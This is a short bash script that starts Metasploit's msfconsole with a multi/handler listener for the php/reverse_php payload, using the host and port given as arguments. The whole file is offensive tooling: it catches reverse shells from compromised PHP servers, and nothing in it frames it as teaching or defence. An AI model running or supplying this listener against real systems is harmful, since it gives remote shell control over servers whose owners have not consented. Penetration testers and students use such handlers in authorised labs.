#!/bin/bash

msfconsole -q -x "use multi/handler; set payload php/reverse_php; set lhost $1; set lport $2; exploit"